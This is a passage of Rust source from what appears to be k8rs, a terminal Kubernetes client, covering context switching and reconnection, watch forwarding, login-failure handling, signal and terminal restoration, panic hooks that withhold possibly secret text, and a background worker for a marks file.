    let forwarding = forwarding(session, rx, InVainOf::default(), move |u| {
        msg(epoch, Box::new(u))
    });
    let again = session.relist.subscribe();
    let watch = StopOnDrop(watch_with_relist(api, config, to_row, tx, again));
    // One task, so that whoever stops it can wait until it sends nothing more.
    session.runtime.spawn(async move {
        let _watch = watch;
        forwarding.await;
    })
}

struct StopOnDrop(JoinHandle<()>);

impl Drop for StopOnDrop {
    fn drop(&mut self) {
        self.0.abort();
    }
}

fn stop_watchers(session: &Session) -> Vec<JoinHandle<()>> {
    let old = session.watch_tasks.take();
    old.iter().for_each(JoinHandle::abort);
    old
}

// --- START FEATURE: switch-context ---
// Order matters: the epoch moves first so nothing of the old context is applied after the reset,
// then every watch stops, then the state is cleared, and only then does the new connection start.
fn switch_context(app: &mut App, session: &Session, context: ContextId) {
    leave_context(app, session, &context);
    begin_connect(session, context);
}

fn leave_context(app: &mut App, session: &Session, next: impl Into<ContextId>) {
    let next = next.into();
    // The reset drops the requests and the `Ops` that would log a cancel.
    cancel_confirm(app);
    start_ops(app, session);
    // Before the forwards end: one that opens from here on sees it, see `serve_forward`.
    session.left_dialog.store(app.confirm_ids, Ordering::SeqCst);
    end_forwards(session, None, ForwardEnd::ContextLeft);
    halt_drains(session, None, Halt::Left);
    session.epoch.set(session.epoch.get() + 1);
    session.connected.set(false);
    session.draft.take();
    stop_connect(session);
    stop_log(session);
    stop_describe(session);
    stop_yaml(session);
    stop_kind(session);
    lock(&session.kind_in_vain).went_well();
    stop_follow(session);
    stop_reports(session);
    stop_version(session);
    stop_watchers(session);
    *session.target.borrow_mut() = next.clone();
    reset_for_context(app, next);
    let tasks = session.op_tasks.borrow();
    tasks.iter().for_each(|task| say_late(app, task));
}

fn stop_connect(session: &Session) {
    if let Some(handle) = session.connect_task.borrow_mut().take() {
        handle.abort();
    }
}

fn begin_connect(session: &Session, context: ContextId) {
    stop_connect(session);
    let (tx, epoch) = (session.tx.clone(), session.epoch.get());
    let added = session.added.clone();
    let handle = session.runtime.spawn(async move {
        let waits = || {
            let _ = tx.send(Msg::LoginWait(epoch));
        };
        let result = reconnect(&context, &added, waits).await;
        let _ = tx.send(Msg::Connected(epoch, Box::new(result)));
    });
    *session.connect_task.borrow_mut() = Some(handle);
}

// A retry loads when connected; after a failed connection it connects again.
#[derive(Debug, PartialEq)]
enum Attempt {
    Load,
    Connect,
}

fn attempt(connected: bool) -> Attempt {
    if connected {
        Attempt::Load
    } else {
        Attempt::Connect
    }
}

fn retry_target(session: &Session) -> ContextId {
    session.target.borrow().clone()
}

fn begin_attempt(session: &Session) {
    match attempt(session.connected.get()) {
        Attempt::Load => begin_load(session),
        Attempt::Connect => begin_connect(session, retry_target(session)),
    }
}

// Until the new connection exists `session.cluster` is still the old context's: no view may
// start a read through it. `resume_view` asks for the kind again once connected. After a refused
// login each read would run the login program, and a list goes on asking.
fn drop_requests_until_connected(app: &mut App, session: &Session) {
    let refused = |f: &Failure| f.kind == k8s::ApiFailure::LoginRefused;
    if !session.connected.get() || app.failure.as_ref().is_some_and(refused) {
        app.nodes_request = false;
        app.kind_request = None;
        app.report_request = None;
        app.version_request = false;
        app.log_request = None;
        app.describe_request = None;
        app.yaml_request = None;
        app.owner_request = None;
        app.scale_request = None;
        app.edit_request = None;
    }
}

// The popup is one line wide; the first line of a setup message is the reason.
fn picker_error(err: &SetupError) -> String {
    bounded(err.message().lines().next().unwrap_or_default())
}

fn connect_failure(err: SetupError) -> Failure {
    match err {
        SetupError::AfterLogin(err) => Failure::after_login(&err),
        SetupError::Other(err) => Failure::from_error(&err),
        // Nothing changes before the user is asked, so no timer. Whole: the end says what to do.
        SetupError::NotAsked { .. } | SetupError::NotKnown { .. } => Failure {
            kind: k8s::ApiFailure::NoClient,
            text: strip_control(&err.message()),
        },
        other => {
            let message = other.message();
            // Each line on its own, and the last one whole: it is a command to paste.
            let (told, command) = message.rsplit_once('\n').unwrap_or((&message, ""));
            let told = told.lines().map(|line| bounded_message(Some(line)));
            let lines: Vec<_> = told.chain([strip_control(command)]).collect();
            let text = lines.join("\n");
            Failure {
                kind: k8s::ApiFailure::Other(text.clone()),
                text,
            }
        }
    }
}

fn on_connected(app: &mut App, session: &Session, result: Result<Cluster, SetupError>) {
    match result {
        Ok(cluster) => {
            app.server = cluster.server.clone();
            app.name_clash = cluster.name_clash;
            app.off_current = cluster.off_current;
            // The name may have been typed before the clash was known.
            app.writes_on &= !cluster.name_clash;
            connect_ops(app, &cluster);
            session.logins.borrow_mut().extend(cluster.login.clone());
            *session.cluster.borrow_mut() = Arc::new(cluster);
            session.connected.set(true);
            begin_load(session);
        }
        Err(err) => {
            if apply_load_failure(app, connect_failure(err)) {
                retry_later(session.tx.clone(), Msg::Retry(session.epoch.get()));
            }
        }
    }
}
// --- END FEATURE: switch-context ---

// A failure that heals by itself, unless each try for it runs the login program.
fn ended_in_vain(mut failure: Failure, gate: Option<Arc<Gate>>, in_vain: &InVainOf) -> Failure {
    let heals = failure.kind.retries_on_its_own() && !failure.is_unreadable();
    if let Some(gate) = gate.filter(|_| heals)
        && tokio::task::block_in_place(|| lock(in_vain).is_enough(&gate, Instant::now()))
    {
        failure.kind = k8s::ApiFailure::LoginNeeded;
    }
    failure
}

// kube may run the login program for every request, so a watch whose login was refused is not left to
// try again: it ends when `rx` is gone. `r` starts it anew.
fn forward<K: Send + 'static>(
    session: &Session,
    rx: async_mpsc::Receiver<KindUpdate<K>>,
    wrap: impl Fn(KindUpdate<K>) -> Msg + Send + 'static,
) {
    forward_counted(session, rx, InVainOf::default(), wrap);
}

// `in_vain` may be older than this watch.
fn forward_counted<K: Send + 'static>(
    session: &Session,
    rx: async_mpsc::Receiver<KindUpdate<K>>,
    in_vain: InVainOf,
    wrap: impl Fn(KindUpdate<K>) -> Msg + Send + 'static,
) {
    session
        .runtime
        .spawn(forwarding(session, rx, in_vain, wrap));
}

fn forwarding<K: Send + 'static>(
    session: &Session,
    mut rx: async_mpsc::Receiver<KindUpdate<K>>,
    in_vain: InVainOf,
    wrap: impl Fn(KindUpdate<K>) -> Msg + Send + 'static,
) -> impl Future<Output = ()> + Send + 'static {
    let login = session.cluster().login.as_ref().map(Arc::downgrade);
    let tx = session.tx.clone();
    async move {
        while let Some(mut update) = rx.recv().await {
            if let KindUpdate::Failed(failure) = update {
                let gate = login.as_ref().and_then(Weak::upgrade);
                let failure = failure.of_login(login.is_some());
                update = KindUpdate::Failed(ended_in_vain(failure, gate, &in_vain));
            }
            let is_over = update.failure().is_some_and(Failure::waits_for_login);
            if tx.send(wrap(update)).is_err() || is_over {
                return;
            }
        }
    }
}

// Not eprintln: it panics when the terminal is gone, and ratatui's panic hook then aborts.
fn print_error(text: &str) {
    let _ = writeln!(std::io::stderr(), "k8rs: {text}");
}

// Not println: it panics when stdout cannot be written.
fn print_answer(text: &str) -> ExitCode {
    match writeln!(std::io::stdout(), "{text}") {
        Ok(()) => ExitCode::SUCCESS,
        Err(err) => {
            print_error(&format!("could not write the answer: {err}"));
            ExitCode::FAILURE
        }
    }
}

fn main() -> ExitCode {
    let args: Vec<String> = std::env::args().skip(1).collect();
    add_panic_hook(args.first().is_some_and(|first| first == login::HELPER));
    let _last = PrintPanics;
    if let [first, rest @ ..] = args.as_slice()
        && first == login::HELPER
    {
        panic_for_test("K8RS_TEST_LOGIN_PANIC");
        return login::run_helper(rest);
    }
    let options = match parse(&args) {
        Command::Run(options) => options,
        Command::Help => {
            return print_answer(USAGE);
        }
        Command::Version => {
            return print_answer(concat!("k8rs ", env!("CARGO_PKG_VERSION")));
        }
        Command::Invalid(msg) => {
            print_error(&format!("{msg}\n\n{USAGE}"));
            return ExitCode::from(2);
        }
    };
    match start(options) {
        Ok(()) => ExitCode::SUCCESS,
        Err(err) => {
            print_error(&err);
            ExitCode::FAILURE
        }
    }
}

// A theme given on the command line is saved for the next start; without one the saved theme is used.
fn choose_flavour(chosen: Option<Flavour>, path: Option<&Path>) -> Flavour {
    match (chosen, path) {
        (Some(flavour), Some(path)) => {
            if let Err(err) = write_saved(path, flavour) {
                print_error(&format!(
                    "could not save the theme to {}: {err}",
                    path.display()
                ));
            }
            flavour
        }
        (Some(flavour), None) => flavour,
        (None, path) => path.and_then(read_saved).unwrap_or(Flavour::Mocha),
    }
}

fn new_session(
    runtime: Runtime,
    cluster: Cluster,
    tx: mpsc::Sender<Msg>,
    marks: mpsc::Sender<MarkJob>,
    added: AddedFiles,
) -> Session {
    Session {
        added,
        target: RefCell::new(cluster.context.clone()),
        runtime,
        logins: RefCell::new(cluster.login.iter().cloned().collect()),
        connect_task: RefCell::new(None),
        cluster: RefCell::new(Arc::new(cluster)),
        epoch: Cell::new(0),
        left_dialog: Arc::default(),
        connected: Cell::new(true),
        tx,
        watch_tasks: RefCell::new(Vec::new()),
        relist: watch::channel(()).0,
        marks,
        marks_pending: Cell::new(0),
        contexts_read: Arc::default(),
        log_task: RefCell::new(None),
        describe_task: RefCell::new(None),
        yaml_task: RefCell::new(None),
        kind_task: RefCell::new(None),
        kind_in_vain: InVainOf::default(),
        report_task: RefCell::new(None),
        version_task: RefCell::new(None),
        follow_task: RefCell::new(None),
        op_tasks: RefCell::new(Vec::new()),
        unanswered: RefCell::default(),
        shells: Arc::default(),
        draft: RefCell::default(),
        alone: Arc::new(AtomicBool::new(true)),
        forwards: Arc::default(),
        login_opening: Cell::new(None),
    }
}

fn start(options: Options) -> Result<(), String> {
    if cfg!(debug_assertions) {
        let _ = thread::spawn(|| panic_for_test("K8RS_TEST_START_PANIC")).join();
    }
    let runtime =
        Runtime::new().map_err(|err| format!("could not start the async runtime: {err}"))?;
    let xdg = std::env::var("XDG_CONFIG_HOME").ok();
    let home = std::env::var("HOME").ok();
    let added = AddedFiles::new(xdg.as_deref(), home.as_deref());
    let asked = runtime
        .block_on(start_context(options.context.as_deref(), &added))
        .map_err(|err| err.message())?;
    let cluster = runtime
        .block_on(connect(asked.as_ref(), &added))
        .map_err(|err| err.message())?;
    let colorterm = std::env::var("COLORTERM").ok();
    let saved = saved_theme_path(xdg.as_deref(), home.as_deref());
    let marks = MarksFile::new(xdg.as_deref(), home.as_deref());
    let flavour = choose_flavour(options.flavour, saved.as_deref());
    let theme = theme(flavour, truecolor(colorterm.as_deref()));
    let mut app = App::new(theme, cluster.context.clone(), cluster.server.clone());
    app.read_only = options.read_only;
    app.name_clash = cluster.name_clash;
    app.off_current = cluster.off_current;
    app.marks = marks.read();
    connect_ops(&mut app, &cluster);
    let (tx, rx) = mpsc::channel();
    let marks_jobs = start_marks_worker(marks, added.clone(), tx.clone());
    let session = new_session(runtime, cluster, tx, marks_jobs, added);
    stop_on_signal(&session)?;
    run_in_terminal(app, session, rx)
}

// --- START FEATURE: terminal-lifecycle ---
// Every way out of the TUI, for good or for a while, is suspend_terminal(): quit, error, panic,
// hand_over(). Without a terminal (ssh without -t) starting is an error, not a panic.
// SIGTERM and SIGHUP become Msg::Stop so they leave the same way (decision 009).
fn stop_on_signal(session: &Session) -> Result<(), String> {
    let _guard = session.runtime.enter();
    let register =
        |kind| signal(kind).map_err(|err| format!("could not listen for signals: {err}"));
    let mut term = register(SignalKind::terminate())?;
    let mut hup = register(SignalKind::hangup())?;
    // Ctrl+C and Ctrl+\ in an editor reach k8rs too, which shares its process group.
    for kind in [SIGINT, SIGQUIT] {
        register_conditional_default(kind, session.alone.clone())
            .map_err(|err| format!("could not listen for signals: {err}"))?;
    }
    let tx = session.tx.clone();
    session.runtime.spawn(async move {
        tokio::select! {
            _ = term.recv() => {}
            _ = hup.recv() => {}
        }
        let _ = tx.send(Msg::Stop);
    });
    Ok(())
}

// Gives the terminal back as the shell expects it. Every path out of the TUI goes through here.
// Silent: when the terminal is gone (ssh drop, window closed) a failed eprintln! panics, and inside
// the panic hook that aborts with a core dump. So ratatui::restore(), which prints, is not used.
fn suspend_terminal() {
    let _ = ratatui::try_restore();
    let _ = execute!(std::io::stdout(), DisableBracketedPaste, Show);
}

// The way back after `suspend_terminal`. A bracketed paste arrives as one `Event::Paste`, not as
// key presses.
fn resume_terminal(terminal: &mut DefaultTerminal) -> std::io::Result<()> {
    enable_raw_mode()?;
    execute!(
        std::io::stdout(),
        EnterAlternateScreen,
        EnableBracketedPaste
    )?;
    // Not clear(): it asks the terminal where the cursor is and reads the answer from the keys.
    let size = terminal.size()?;
    terminal.resize(size.into())
}

// Runs `work` with the terminal in its hands, then takes it back. The keys go to `work` only, so
// the reader stops first; `None` when it is in the middle of a key and `work` did not run.
// Keys typed before are dropped, and so are those `work` did not read, or they would act on k8rs
// afterwards. `work` gets the other messages that waited: apply them before any newer one.
fn hand_over<T>(
    terminal: &mut DefaultTerminal,
    reader: &mut TerminalReader,
    rx: &mpsc::Receiver<Msg>,
    work: impl FnOnce(Vec<Msg>) -> T,
) -> std::io::Result<Option<T>> {
    if !reader.stop()? {
        return Ok(None);
    }
    let waiting = rx.try_iter().filter(|msg| !is_input(msg)).collect();
    suspend_terminal();
    let done = work(waiting);
    resume_terminal(terminal)?;
    // Without a terminal of its own there is nothing to drop.
    let _ = tty::drop_keys();
    *reader = spawn_terminal_reader(reader.tx.clone());
    Ok(Some(done))
}

fn is_input(msg: &Msg) -> bool {
    matches!(msg, Msg::Terminal(Event::Key(_) | Event::Paste(_)))
}

// Only between two draws: then k8rs has the terminal.
fn send_copy(app: &mut App, out: &mut impl std::io::Write) {
    if let Some(text) = app.copy_request.take() {
        let sent = write_copy(out, &text);
        copy_told(app, &text, &sent);
    }
}

fn write_copy(out: &mut impl std::io::Write, text: &str) -> std::io::Result<()> {
    execute!(out, CopyToClipboard::to_clipboard_from(text))
}

fn panic_for_test(name: &str) {
    if cfg!(debug_assertions)
        && let Ok(text) = std::env::var(name)
    {
        panic!("{name} is set: {text}");
    }
}

// The shell command of a test (K8RS_TEST_HAND_OVER), run once with the terminal in its hands.
// Tried again until it runs, unless K8RS_TEST_HAND_OVER_ONCE is set.
fn hand_over_for_test(
    terminal: &mut DefaultTerminal,
    reader: &mut TerminalReader,
    rx: &mpsc::Receiver<Msg>,
    script: &mut Option<OsString>,
) -> std::io::Result<Vec<Msg>> {
    let Some(text) = script.as_ref().filter(|_| cfg!(debug_assertions)) else {
        return Ok(Vec::new());
    };
    let run = |waiting| {
        let times = std::env::var("K8RS_TEST_THREAD_PANICS").map_or(1, |n| n.parse().unwrap_or(1));
        // Called by its address, `unwrap` panics at its own place in the standard library.
        let unwrap: fn(Result<(), String>) = Result::unwrap;
        if let Ok(text) = std::env::var("K8RS_TEST_LIBRARY_PANIC") {
            let _ = thread::spawn(move || unwrap(Err(text))).join();
        }
        for _ in 0..times {
            let _ = thread::spawn(|| panic_for_test("K8RS_TEST_THREAD_PANIC")).join();
        }
        std::process::Command::new("sh")
            .arg("-c")
            .arg(text)
            .status()
            .map(|_| waiting)
    };
    let Some(waiting) = hand_over(terminal, reader, rx, run)? else {
        if std::env::var_os("K8RS_TEST_HAND_OVER_ONCE").is_some() {
            *script = None;
        }
        return Ok(Vec::new());
    };
    *script = None;
    waiting
}

// Terminal's Drop prints its errors, so it never runs; see `suspend_terminal`.
fn leave_terminal(terminal: DefaultTerminal) {
    suspend_terminal();
    std::mem::forget(terminal);
}

// What the panics outside the main thread said while the terminal was in use, for the shell
// afterwards.
struct Panics {
    texts: Vec<String>,
    more: usize,
}

const NO_PANICS: Panics = Panics {
    texts: Vec::new(),
    more: 0,
};
static PANICS: Mutex<Panics> = Mutex::new(NO_PANICS);
const MAX_PANICS: usize = 10;
const PANIC_CLEANER: &str = "panic-cleaner";

// Set once the TUI takes the terminal, and never unset: what is kept is said by `print_panics`.
static TUI_STARTED: AtomicBool = AtomicBool::new(false);

// Only the main thread's panic ends k8rs. One of another thread leaves the terminal alone: k8rs
// goes on, or another program has it. So `ratatui::try_init`, whose hook takes it back for every
// thread, is not used, nor Rust's own hook, which prints the text as it is. Set once: a second
// `set_hook` could wait for ever for a panic that is being cleaned.
fn add_panic_hook(is_login_helper: bool) {
    let main = thread::current().id();
    std::panic::set_hook(Box::new(move |info| {
        let current = thread::current();
        if current.name() == Some(PANIC_CLEANER) {
            return;
        }
        let is_main = current.id() == main;
        let in_tui = || TUI_STARTED.load(Ordering::Relaxed);
        if is_main && in_tui() {
            suspend_terminal();
            print_panics();
        }
        // The helper has the login in its hands, and no rule finds every token in a text.
        let text = if is_login_helper {
            panic_place(info)
        } else {
            panic_text(info)
        };
        // Asked again: the TUI may have started while the text was cleaned.
        if !is_main && in_tui() {
            return keep_panic(text);
        }
        print_error(&text);
        print_backtrace();
    }));
}

fn panic_place(info: &PanicHookInfo) -> String {
    let at = info.location().map(|at| format!(" at {at}"));
    let at = at.unwrap_or_default();
    format!("panicked{at}; its text is not shown, it may hold a secret")
}

// The files of a library have a path of their own, such as the one of the cargo registry.
fn is_own_code(info: &PanicHookInfo) -> bool {
    let src = file!().trim_end_matches("main.rs");
    info.location().is_some_and(|at| at.file().starts_with(src))
}

// A panic can quote text of the API, and one of a parser the file or the login it reads. A panic
// inside the hook aborts k8rs, and the cleaning may be what panicked, so it has its own thread.
fn panic_text(info: &PanicHookInfo) -> String {
    if !is_own_code(info) {
        return panic_place(info);
    }
    let text = info.to_string();
    let clean = move || {
        panic_for_test("K8RS_TEST_CLEAN_PANIC");
        bounded(&message_text(Some(&text)).replace('\n', " "))
    };
    let cleaner = thread::Builder::new().name(PANIC_CLEANER.into());
    let cleaned = cleaner.spawn(clean).ok().and_then(|t| t.join().ok());
    cleaned.unwrap_or_else(|| panic_place(info))
}

fn keep_panic(text: String) {
    if let Ok(mut panics) = PANICS.lock() {
        if panics.texts.len() < MAX_PANICS {
            panics.texts.push(text);
        } else {
            panics.more += 1;
        }
    }
}

// Each is said once.
fn print_panics() {
    let taken = PANICS
        .lock()
        .map(|mut all| std::mem::replace(&mut *all, NO_PANICS));
    let Panics { texts, more } = taken.unwrap_or(NO_PANICS);
    texts.iter().for_each(|text| print_error(text));
    match more {
        0 => {}
        1 => print_error("1 more panic"),
        more => print_error(&format!("{more} more panics")),
    }
}

// It has names of functions and files only.
fn print_backtrace() {
    let trace = Backtrace::capture();
    let is_full = std::env::var_os("RUST_BACKTRACE").is_some_and(|set| set == "full");
    let _ = match trace.status() {
        BacktraceStatus::Captured if is_full => {
            writeln!(std::io::stderr(), "stack backtrace:\n{trace:#}")
        }
        BacktraceStatus::Captured => writeln!(std::io::stderr(), "stack backtrace:\n{trace}"),
        _ => writeln!(
            std::io::stderr(),
            "note: run with RUST_BACKTRACE=1 to see where it came from"
        ),
    };
}

// Dropped last, also when the main thread panics.
struct PrintPanics;

impl Drop for PrintPanics {
    fn drop(&mut self) {
        print_panics();
    }
}

fn init_terminal() -> std::io::Result<DefaultTerminal> {
    enable_raw_mode()?;
    execute!(std::io::stdout(), EnterAlternateScreen)?;
    ratatui::Terminal::new(CrosstermBackend::new(std::io::stdout()))
}

// Before the last look for shells, so that none connects after it and stays in its container. Gives
// what is still to say of them: nothing of one that connected, because it is ended then.
fn cut_unanswered(session: &Session) -> Vec<String> {
    let tasks = session.unanswered.take();
    tasks.iter().for_each(|task| task.handle.abort());
    session.runtime.block_on(async {
        let by = tokio::time::Instant::now() + RUNTIME_EXIT_LIMIT;
        let mut told = Vec::new();
        for Unanswered {
            handle,
            place,
            says,
        } in tasks
        {
            // One that is held up by a disk stops when the runtime does.
            let over = tokio::time::timeout_at(by, handle).await;
            let text = says.and_then(|says| match over {
                Ok(Ok(answer)) => answer,
                _ => Some(says),
            });
            told.extend(text.map(|text| placed(&place, &text)));
        }
        told
    })
}

// Dropping the runtime would wait for a login program. The rest writes to the disk too, so it has a
// thread of its own.
fn end_session(session: Session, limit: Duration) -> Option<String> {
    let by = Instant::now() + limit;
    let mut told = cut_unanswered(&session);
    told.extend(finish_shells(&session, limit));
    session.runtime.shutdown_timeout(RUNTIME_EXIT_LIMIT);
    let logins = (session.logins, session.cluster);
    let (tx, ended) = mpsc::channel::<()>();
    thread::spawn(move || {
        let _tx = tx;
        drop(logins);
        panic_for_test("K8RS_TEST_LATE_PANIC");
    });
    // Closes when the thread is over. Some time is left for it also when a shell took all of it.
    let left = by.saturating_duration_since(Instant::now());
    let _ = ended.recv_timeout(left.max(RUNTIME_EXIT_LIMIT));
    (!told.is_empty()).then(|| told.join("\n"))
}

fn run_in_terminal(mut app: App, session: Session, rx: mpsc::Receiver<Msg>) -> Result<(), String> {
    TUI_STARTED.store(true, Ordering::Relaxed);
    match init_terminal() {
        Ok(mut terminal) => {
            begin_load(&session);
            let result = execute!(std::io::stdout(), EnableBracketedPaste)
                .and_then(|()| run(&mut terminal, &mut app, &session, &rx))
                .map_err(|err| format!("terminal error: {err}"));
            leave_terminal(terminal);
            if let Some(text) = leave_ops(&mut app, &session, OP_EXIT_LIMIT) {
                for line in text.lines() {
                    print_error(line);
                }
            }
            if let Some(text) = finish_marks(&session, &rx, MARKS_EXIT_LIMIT) {
                print_error(&text);
            }
            print_panics();
            // Not with what `end_session` says: Ctrl+C may end its waits, and this with them.
            for text in cut_unanswered(&session) {
                print_error(&text);
            }
            if let Some(text) = end_session(session, OP_EXIT_LIMIT) {
                text.lines().for_each(print_error);
            }
            // A message that nobody read may still have the text of an edit.
            drop((app, rx));
            edit::left_behind()
                .iter()
                .for_each(|text| print_error(text));
            result
        }
        Err(err) => {
            // Raw mode is on if only the alternate screen failed; otherwise this does nothing.
            if let Err(reset) = disable_raw_mode() {
                print_error(&format!("could not reset the terminal: {reset}"));
            }
            Err(format!("needs an interactive terminal ({err})"))
        }
    }
}
// --- END FEATURE: terminal-lifecycle ---

enum Wait {
    Msg(Msg),
    Woke,
    Closed,
}

fn wait(rx: &mpsc::Receiver<Msg>, wake: Option<Duration>) -> Wait {
    let got = match wake {
        Some(after) => rx.recv_timeout(after),
        None => rx.recv().map_err(|_| RecvTimeoutError::Disconnected),
    };
    match got {
        Ok(msg) => Wait::Msg(msg),
        Err(RecvTimeoutError::Timeout) => Wait::Woke,
        Err(RecvTimeoutError::Disconnected) => Wait::Closed,
    }
}

fn apply_key(app: &mut App, session: &Session, key: KeyEvent) {
    handle_key(app, key);
    if std::mem::take(&mut app.contexts_request) {
        let _ = session.marks.send(MarkJob::Read);
        read_contexts(session, read_all_contexts);
    }
    if let Some(request) = app.mark_request.take()
        && session.marks.send(MarkJob::Change(request)).is_ok()
    {
        session.marks_pending.update(|n| n + 1);
    }
    start_file_request(app, session);
}

fn start_file_request(app: &mut App, session: &Session) {
    let (job, changes) = match app.file_request.take() {
        Some(FileRequest::Look(id, path)) => (MarkJob::Look(id, path), 0),
        Some(FileRequest::LookFound(id, path)) => (MarkJob::LookFound(id, path), 0),
        Some(FileRequest::Forget(path)) => (MarkJob::Forget(path), 1),
        Some(FileRequest::Add(path)) => (MarkJob::Add(path), 1),
        None => return,
    };
    if session.marks.send(job).is_ok() {
        session.marks_pending.update(|n| n + changes);
    }
}

// On a thread of its own: a disk that gives no answer would hold up the marks.
fn look_at_file(
    (id, path): (u64, PathBuf),
    tx: mpsc::Sender<Msg>,
    look: impl FnOnce(&Path) -> Result<Logins, String> + Send + 'static,
) {
    thread::spawn(move || {
        let logins = look(&path);
        let _ = tx.send(Msg::FileLooked(id, path, logins));
    });
}

enum MarkJob {
    Read,
    Change(MarkRequest),
    Forget(PathBuf),
    Look(u64, PathBuf),
    LookFound(u64, PathBuf),
    Add(PathBuf),
}

// Off the loop for the same reason as `read_contexts`, and one job after the other: an older read
// can never undo a mark set since.
fn start_marks_worker(
    file: MarksFile,
    added: AddedFiles,
    tx: mpsc::Sender<Msg>,
) -> mpsc::Sender<MarkJob> {
    let (jobs, queue) = mpsc::channel();
    thread::spawn(move || {
        for job in queue {
            let answer = match job {
                MarkJob::Read => Msg::Marks(file.read()),
                MarkJob::Change(request) => {
                    let (marks, error) = file.change(&request.context, request.protect);
                    Msg::MarkChanged(marks, error)
                }
                MarkJob::Forget(path) => {
                    let error = added.remove(&path);
                    Msg::FilesChanged(file.read(), error)
                }
                MarkJob::Look(id, path) => {
                    let added = added.clone();
                    look_at_file((id, path), tx.clone(), move |path| look_into(path, &added));
                    continue;
                }
                MarkJob::LookFound(id, path) => {
                    look_at_file((id, path), tx.clone(), look_found);
                    continue;
                }
                MarkJob::Add(path) => {
                    let error = file.drop_exceptions(&path);
                    let error = error.or_else(|| added.add(&path));
                    Msg::FileAdded(path, file.read(), error)
                }
            };
            if tx.send(answer).is_err() {
                return;
            }
        }
    });
    jobs
}

// A mark asked for just before leaving must not be lost without a word; a stalled disk must not
// hold the exit either. The text says what went wrong.
fn finish_marks(session: &Session, rx: &mpsc::Receiver<Msg>, limit: Duration) -> Option<String> {
    let end = Instant::now() + limit;
    let mut failed = None;
    while session.marks_pending.get() > 0 {
        match rx.recv_timeout(end.saturating_duration_since(Instant::now())) {
            Ok(
                Msg::MarkChanged(marks, error)
                | Msg::FilesChanged(marks, error)
                | Msg::FileAdded(_, marks, error),
            ) => {
                session.marks_pending.update(|n| n - 1);
                failed = error.or(marks.unread).or(failed);
            }
            Ok(_) => {}
            Err(_) => {
                return Some(CHANGE_UNSAVED.into());
            }
        }
    }
    failed
}

fn read_all_contexts() -> (OwnContexts, Listed) {
    let var = |name| std::env::var(name).ok();
    let added = AddedFiles::new(var("XDG_CONFIG_HOME").as_deref(), var("HOME").as_deref()).read();
    let (listed, problem) = list_all(added);
    let is_enough = added_are_enough(&listed, std::env::var_os("KUBECONFIG").as_deref());
    (own_contexts(list_contexts(), is_enough), (listed, problem))
}

// A kubeconfig that is not there is then no error, unless `$KUBECONFIG` names one.
fn added_are_enough(listed: &[AddedContexts], kubeconfig: Option<&OsStr>) -> bool {
    !listed.is_empty() && kubeconfig.is_none_or(OsStr::is_empty)
}

fn own_contexts(read: Result<(Vec<String>, Clashes), SetupError>, is_enough: bool) -> OwnContexts {
    match read {
        Err(SetupError::NoKubeconfig { .. }) if is_enough => Ok(Default::default()),
        read => read.map_err(|err| picker_error(&err)),
    }
}

// The kubeconfig may sit on a stalled mount: the read must never hold the loop, or `q` is dead.
fn read_contexts(session: &Session, read: impl FnOnce() -> (OwnContexts, Listed) + Send + 'static) {
    let (tx, latest) = (session.tx.clone(), session.contexts_read.clone());
    let id = latest.fetch_add(1, Ordering::SeqCst) + 1;
    thread::spawn(move || {
        let (own, added) = read();
        if latest.load(Ordering::SeqCst) == id {
            let _ = tx.send(Msg::Contexts(own, added));
        }
    });
}

fn on_kind_update(app: &mut App, session: &Session, id: u64, update: KindUpdate<TableRow>) {
    if apply_kind(app, id, update) {
        stop_kind(session);
        retry_later(session.tx.clone(), Msg::KindRetry(id));
    }
}

fn apply_log_msg(app: &mut App, session: &Session, msg: Msg) {
    match msg {
        Msg::LogSignal(id, Signal::Open) => apply_log(app, id, LogEvent::Open),
        Msg::LogSignal(id, Signal::Lines) => {
            apply_log(app, id, LogEvent::Lines(drain_log(session, id)));
        }
        Msg::LogOver(id, source, result) => {
            apply_log(app, id, LogEvent::Lines(drain_log(session, id)));
            apply_log(app, id, LogEvent::Over(source, *result));
        }
        Msg::LogEnd(id, result, refused) => {
            apply_log(app, id, LogEvent::Lines(drain_log(session, id)));
            let end = match *result {
                Err(failure) if refused => LogEvent::Refused(failure),
                result => LogEvent::End(result),
            };
            apply_log(app, id, end);
        }
        _ => {}
    }
}

fn apply_store_msg(app: &mut App, msg: Msg) {
    // The answer to the login, or its failure, which `take_msg` keeps.
    app.login_wait = false;
    match msg {
        Msg::Nodes(_, update) => apply_nodes(app, *update),
        Msg::Pods(_, update) => apply_pods(app, *update),
        Msg::Events(_, update) => apply_events(app, *update),
        Msg::Creates(_, update) => apply_creates(app, *update),
        Msg::Jobs(_, update) => apply_jobs(app, *update),
        Msg::Hpas(_, update) => apply_hpas(app, *update),
        _ => {}
    }
}

// The failure of a watch or a log that belongs to what is on screen now.
fn watch_failure<'a>(app: &App, session: &Session, msg: &'a Msg) -> Option<&'a Failure> {
    let epoch = session.epoch.get();
    let describe = app.describe.as_ref().map(|v| v.id);
    let yaml = app.yaml.as_ref().map(|v| v.id);
    let log = app.log.as_ref().map(|v| v.id);
    let follow = app.follow.as_ref().map(|f| f.id);
    match msg {
        Msg::Nodes(of, update) if *of == epoch => update.failure(),
        Msg::Pods(of, update) if *of == epoch => update.failure(),
        Msg::Events(of, update) if *of == epoch => update.failure(),
        Msg::Creates(of, update) if *of == epoch => update.failure(),
        Msg::Jobs(of, update) if *of == epoch => update.failure(),
        Msg::Hpas(of, update) if *of == epoch => update.failure(),
        Msg::Kind(id, update) if *id == app.resources.id => update.failure(),
        Msg::Report(id, update) if *id == app.reports.id => update.failure(),
        Msg::Describe(id, event) if Some(*id) == describe => event.failure(),
        Msg::Yaml(id, update) if Some(*id) == yaml => update.failure(),
        Msg::Follow(id, update) if Some(*id) == follow => update.failure(),
        // The end of the whole read says it once more, maybe after a new login.
        Msg::LogOver(id, _, result) if Some(*id) == log => result.as_ref().as_ref().err(),
        _ => None,
    }
}

// They end at once, unless one stands in a call that blocks; `r` does not wait longer for that.
const LAST_MESSAGES: Duration = Duration::from_secs(2);

// Lets the login program run again; `Msg::LoginOpened` then starts the watches. When that cannot be
// done, only a new connection has a directory that works.
fn begin_login(session: &Session) {
    let (cluster, tx, epoch) = (session.cluster(), session.tx.clone(), session.epoch.get());
    session.login_opening.set(Some(epoch));
    let old = stop_watchers(session);
    session.runtime.spawn(async move {
        // `take_msg` tells their last messages from those of the new ones by `LoginOpened`.
        let ended = async {
            for task in old {
                let _ = task.await;
            }
        };
        let _ = tokio::time::timeout(LAST_MESSAGES, ended).await;
        let open = tokio::task::spawn_blocking(move || open_login(&cluster));
        let opened = open.await.unwrap_or(false);
        let _ = tx.send(if opened {
